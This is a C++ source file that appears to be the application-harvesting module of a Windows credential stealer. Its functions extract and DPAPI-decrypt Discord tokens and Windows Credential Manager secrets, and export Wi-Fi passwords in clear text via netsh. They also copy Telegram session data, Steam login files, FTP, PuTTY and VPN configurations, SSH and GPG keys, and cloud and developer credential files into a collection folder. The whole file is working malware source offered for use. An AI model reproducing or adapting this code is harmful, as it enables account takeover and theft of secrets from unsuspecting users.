#include "apps.h"
#include "cfg.h"
#include "util.h"

#include <wincred.h>
#include <wincrypt.h>

namespace vsp::apps {

namespace {

bool dpapi_bytes(const Byte& in, Byte& out) {
    if (in.empty()) return false;
    DATA_BLOB src{ (DWORD)in.size(), const_cast<BYTE*>(in.data()) };
    DATA_BLOB dst{};
    if (!CryptUnprotectData(&src, nullptr, nullptr, nullptr, nullptr, 0, &dst)) return false;
    out.assign(dst.pbData, dst.pbData + dst.cbData);
    LocalFree(dst.pbData);
    return true;
}

bool is_b64_char(char c) {
    return (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') ||
           (c >= '0' && c <= '9') || c == '+' || c == '/' || c == '=';
}

bool looks_like_token(const std::string& s) {
    if (s.size() < 50 || s.size() > 120) return false;
    int dots = 0;
    for (char c : s) {
        if (c == '.') { ++dots; continue; }
        if (!(is_b64_char(c) || c == '-' || c == '_')) return false;
    }
    return dots == 2;
}

// Discord's leveldb keeps plaintext tokens plus a DPAPI-wrapped variant under a
// rickroll marker.
void scan_discord_store(const std::wstring& file, std::set<std::string>& found) {
    Byte raw;
    if (!fs::read_file(file, raw, CFG_MAX_FILE_BYTES)) return;
    std::string data(raw.begin(), raw.end());

    for (size_t i = 0; i + 24 < data.size(); ++i) {
        if (data.compare(i, 12, "dQw4w9WgXcQ:") == 0) {
            size_t s = i + 12;
            size_t e = s;
            while (e < data.size() && is_b64_char(data[e])) ++e;
            if (e - s < 40) continue;

            Byte blob = b64_decode(std::string_view(data.data() + s, e - s));
            Byte plain;
            if (dpapi_bytes(blob, plain)) {
                std::string tok(plain.begin(), plain.end());
                if (looks_like_token(tok)) found.insert(tok);
            }
            i = e;
        }
    }

    // Plaintext sweep.
    for (size_t i = 0; i + 50 < data.size(); ++i) {
        char c = data[i];
        if (!(is_b64_char(c) || c == '-' || c == '_')) continue;
        size_t e = i;
        while (e < data.size() && (is_b64_char(data[e]) || data[e] == '-' || data[e] == '_')) ++e;
        if (e - i >= 50 && e - i <= 120) {
            std::string cand = data.substr(i, e - i);
            if (looks_like_token(cand)) found.insert(cand);
        }
        i = e ? e - 1 : i;
    }
}

} // namespace

void discord(browsers::Sink& sink) {
    static const wchar_t* kDirs[] = {
        L"discord", L"discordcanary", L"discordptb", L"Lightcord", L"discorddevelopment",
    };

    std::set<std::string> found;
    std::wstring ad = fs::app_data();

    for (auto* d : kDirs) {
        std::wstring base = fs::join(ad, d);
        std::wstring ls = fs::join(base, L"Local Storage\\leveldb");
        if (!fs::is_dir(ls)) continue;

        for (auto& f : fs::list_dir(ls, false)) {
            if (!ends_with_ci(narrow(f), ".ldb") && !ends_with_ci(narrow(f), ".log")) continue;
            scan_discord_store(fs::join(ls, f), found);
        }

        std::wstring raw = fs::join(fs::join(fs::join(sink.root, L"Apps"), L"discord"), d);
        fs::ensure_dir(raw);
        for (auto& f : fs::list_dir(ls, false))
            fs::copy_shared(fs::join(ls, f), fs::join(raw, f), 2u << 20);
    }

    std::string body;
    for (auto& t : found) body += t + "\r\n";
    if (!body.empty()) {
        fs::append_text(fs::join(sink.root, L"Discord.txt"), body);
        sink.note(L"discord: " + std::to_wstring(found.size()) + L" token(s)");
    }
}

void steam(browsers::Sink& sink) {
    std::wstring path = reg::get_str(HKEY_CURRENT_USER, L"Software\\Valve\\Steam", L"SteamPath");
    if (path.empty())
        path = reg::get_str(HKEY_LOCAL_MACHINE, L"SOFTWARE\\WOW6432Node\\Valve\\Steam", L"InstallPath");
    if (path.empty()) {
        for (auto& pf : { fs::program_files_x86(), fs::program_files() }) {
            std::wstring guess = fs::join(pf, L"Steam");
            if (fs::is_dir(guess)) { path = guess; break; }
        }
    }
    if (path.empty() || !fs::is_dir(path)) return;

    std::wstring dst = fs::join(fs::join(sink.root, L"Apps"), L"steam");
    fs::ensure_dir(dst);

    for (auto* rel : { L"config\\config.vdf", L"config\\loginusers.vdf" }) {
        std::wstring src = fs::join(path, rel);
        if (fs::exists(src)) {
            fs::copy_shared(src, fs::join(dst, rel + 8), CFG_MAX_FILE_BYTES);
            sink.note(std::wstring(L"steam: ") + rel);
        }
    }

    for (auto& f : fs::list_dir(path, false)) {
        if (f.rfind(L"ssfn", 0) != 0) continue;
        if (fs::copy_shared(fs::join(path, f), fs::join(dst, f), 1u << 20))
            sink.note(L"steam: " + f);
    }
}

void telegram(browsers::Sink& sink) {
    std::wstring td = fs::join(fs::app_data(), L"Telegram Desktop\\tdata");
    if (!fs::is_dir(td)) return;

    std::wstring dst = fs::join(fs::join(sink.root, L"Apps"), L"telegram");
    fs::ensure_dir(dst);

    size_t budget = CFG_MAX_TDATA_BYTES;
    for (auto& f : fs::list_dir(td, false)) {
        if (!budget) break;
        u64 sz = fs::size(fs::join(td, f));
        if (!sz || sz > budget) continue;
        if (fs::copy_shared(fs::join(td, f), fs::join(dst, f), (size_t)sz)) budget -= (size_t)sz;
    }
    sink.note(L"telegram: tdata copied");
}

void ftp_clients(browsers::Sink& sink) {
    std::wstring ad = fs::app_data();
    std::wstring dst = fs::join(fs::join(sink.root, L"Apps"), L"ftp");
    fs::ensure_dir(dst);

    std::wstring fz = fs::join(ad, L"FileZilla");
    for (auto* f : { L"recentservers.xml", L"sitemanager.xml", L"filezilla.xml" }) {
        std::wstring src = fs::join(fz, f);
        if (fs::exists(src) && fs::copy_shared(src, fs::join(dst, f), 1u << 20))
            sink.note(std::wstring(L"ftp: filezilla ") + f);
    }

    std::wstring winscp = fs::join(ad, L"WinSCP.ini");
    if (fs::exists(winscp) && fs::copy_shared(winscp, fs::join(dst, L"WinSCP.ini"), 1u << 20))
        sink.note(L"ftp: winscp");

    std::wstring mremote = fs::join(ad, L"mRemoteNG\\confCons.xml");
    if (fs::exists(mremote) && fs::copy_shared(mremote, fs::join(dst, L"confCons.xml"), 1u << 20))
        sink.note(L"ftp: mremoteng");

    // PuTTY sessions live only in the registry.
    std::string putty;
    HKEY k{};
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\SimonTatham\\PuTTY\\Sessions", 0,
                      KEY_READ, &k) == ERROR_SUCCESS) {
        DWORD idx = 0;
        wchar_t name[512];
        while (true) {
            DWORD len = (DWORD)std::size(name);
            if (RegEnumKeyExW(k, idx++, name, &len, nullptr, nullptr, nullptr, nullptr) != ERROR_SUCCESS)
                break;
            putty += "[" + narrow(name) + "]\r\n";
            for (auto* v : { L"HostName", L"UserName", L"PortNumber" }) {
                HKEY sk{};
                if (RegOpenKeyExW(k, name, 0, KEY_READ, &sk) != ERROR_SUCCESS) continue;
                wchar_t buf[512]{};
                DWORD bytes = sizeof buf, type = 0;
                if (RegQueryValueExW(sk, v, nullptr, &type, (BYTE*)buf, &bytes) == ERROR_SUCCESS)
                    putty += narrow(v) + ": " + narrow(buf) + "\r\n";
                RegCloseKey(sk);
            }
            putty += "\r\n";
        }
        RegCloseKey(k);
    }
    if (!putty.empty()) fs::append_text(fs::join(dst, L"putty.txt"), putty);
}

void vpn(browsers::Sink& sink) {
    std::wstring dst = fs::join(fs::join(sink.root, L"Apps"), L"vpn");
    fs::ensure_dir(dst);

    struct Item { const wchar_t* rel; const wchar_t* as; };
    static const Item kItems[] = {
        { L"OpenVPN\\config", L"openvpn" },
        { L"NordVPN",         L"nordvpn" },
        { L"ProtonVPN",       L"protonvpn" },
        { L"Mullvad VPN",     L"mullvad" },
        { L"WireGuard",       L"wireguard" },
    };

    std::wstring ad = fs::app_data();
    for (auto& it : kItems) {
        std::wstring src = fs::join(ad, it.rel);
        if (!fs::exists(src)) continue;

        if (fs::is_dir(src)) {
            std::wstring d = fs::join(dst, it.as);
            fs::ensure_dir(d);
            for (auto& f : fs::list_dir(src, false))
                fs::copy_shared(fs::join(src, f), fs::join(d, f), 1u << 20);
            sink.note(std::wstring(L"vpn: ") + it.as);
        }
    }
}

void keys(browsers::Sink& sink) {
    std::wstring up = fs::user_profile();
    std::wstring dst = fs::join(fs::join(sink.root, L"Keys"), L"profile");
    fs::ensure_dir(dst);

    static const wchar_t* kFiles[] = {
        L".git-credentials", L".npmrc", L".docker\\config.json", L".kube\\config",
        L".aws\\credentials", L".aws\\config", L".azure\\azureProfile.json",
    };
    for (auto* rel : kFiles) {
        std::wstring src = fs::join(up, rel);
        if (!fs::exists(src)) continue;
        std::wstring as = replace_all(narrow(rel), "\\", "_");
        if (fs::copy_shared(src, fs::join(dst, widen(as)), CFG_MAX_FILE_BYTES))
            sink.note(std::wstring(L"key: ") + rel);
    }

    for (auto* dir : { L".ssh", L".gnupg" }) {
        std::wstring src = fs::join(up, dir);
        if (!fs::is_dir(src)) continue;
        std::wstring d = fs::join(dst, dir + 1);
        fs::ensure_dir(d);
        for (auto& f : fs::list_dir(src, false)) {
            if (f == L"known_hosts" || f == L"known_hosts.old") continue;
            fs::copy_shared(fs::join(src, f), fs::join(d, f), 1u << 20);
        }
        sink.note(std::wstring(L"key: ") + dir);
    }
}

void credentials(browsers::Sink& sink) {
    DWORD count = 0;
    PCREDENTIALW* list = nullptr;
    if (!CredEnumerateW(nullptr, 0, &count, &list)) return;
    VSP_DEFER(CredFree(list));

    std::string body;
    for (DWORD i = 0; i < count; ++i) {
        auto* c = list[i];
        if (!c) continue;

        Byte blob((u8*)c->CredentialBlob, (u8*)c->CredentialBlob + c->CredentialBlobSize);
        Byte plain;
        if (!dpapi_bytes(blob, plain)) continue;

        body += "TARGET: " + narrow(c->TargetName ? c->TargetName : L"") + "\r\n";
        if (c->UserName) body += "USER: " + narrow(c->UserName) + "\r\n";
        body += "SECRET: " + std::string(plain.begin(), plain.end()) + "\r\n---\r\n";
    }
    if (!body.empty()) {
        fs::append_text(fs::join(sink.root, L"Credentials.txt"), body);
        sink.note(L"credential manager: " + std::to_wstring(count) + L" entries");
    }
}

void wifi(browsers::Sink& sink, const std::wstring& temp_root) {
    std::wstring out = fs::join(temp_root, L"wlan_" + rand_hex(4));
    fs::ensure_dir(out);

    std::wstring cmd = L"netsh wlan export profile key=clear folder=\"" + out + L"\"";
    proc::capture(cmd, 20000);

    std::string body;
    for (auto& f : fs::list_dir(out, false)) {
        Byte raw;
        if (!fs::read_file(fs::join(out, f), raw, 1u << 20)) continue;
        std::string xml(raw.begin(), raw.end());

        size_t s = xml.find("<keyMaterial>");
        if (s == std::string::npos) continue;
        s += 13;
        size_t e = xml.find("</keyMaterial>", s);
        if (e == std::string::npos) continue;

        size_t ns = xml.find("<name>");
        std::string ssid;
        if (ns != std::string::npos) {
            ns += 6;
            size_t ne = xml.find("</name>", ns);
            if (ne != std::string::npos) ssid = xml.substr(ns, ne - ns);
        }

        body += "SSID: " + ssid + "\r\nPSK: " + xml.substr(s, e - s) + "\r\n---\r\n";
    }

    fs::remove_tree(out);
    if (!body.empty()) {
        fs::append_text(fs::join(sink.root, L"Wifi.txt"), body);
        sink.note(L"wifi: profiles exported");
    }
}

void harvest(browsers::Sink& sink, const std::wstring& temp_root) {
    discord(sink);
    steam(sink);
    telegram(sink);
    ftp_clients(sink);
    vpn(sink);
    keys(sink);

#if CFG_ENABLE_CREDMGR
    credentials(sink);
#endif
#if CFG_ENABLE_WIFI
    wifi(sink, temp_root);
#endif
}

} // namespace vsp::apps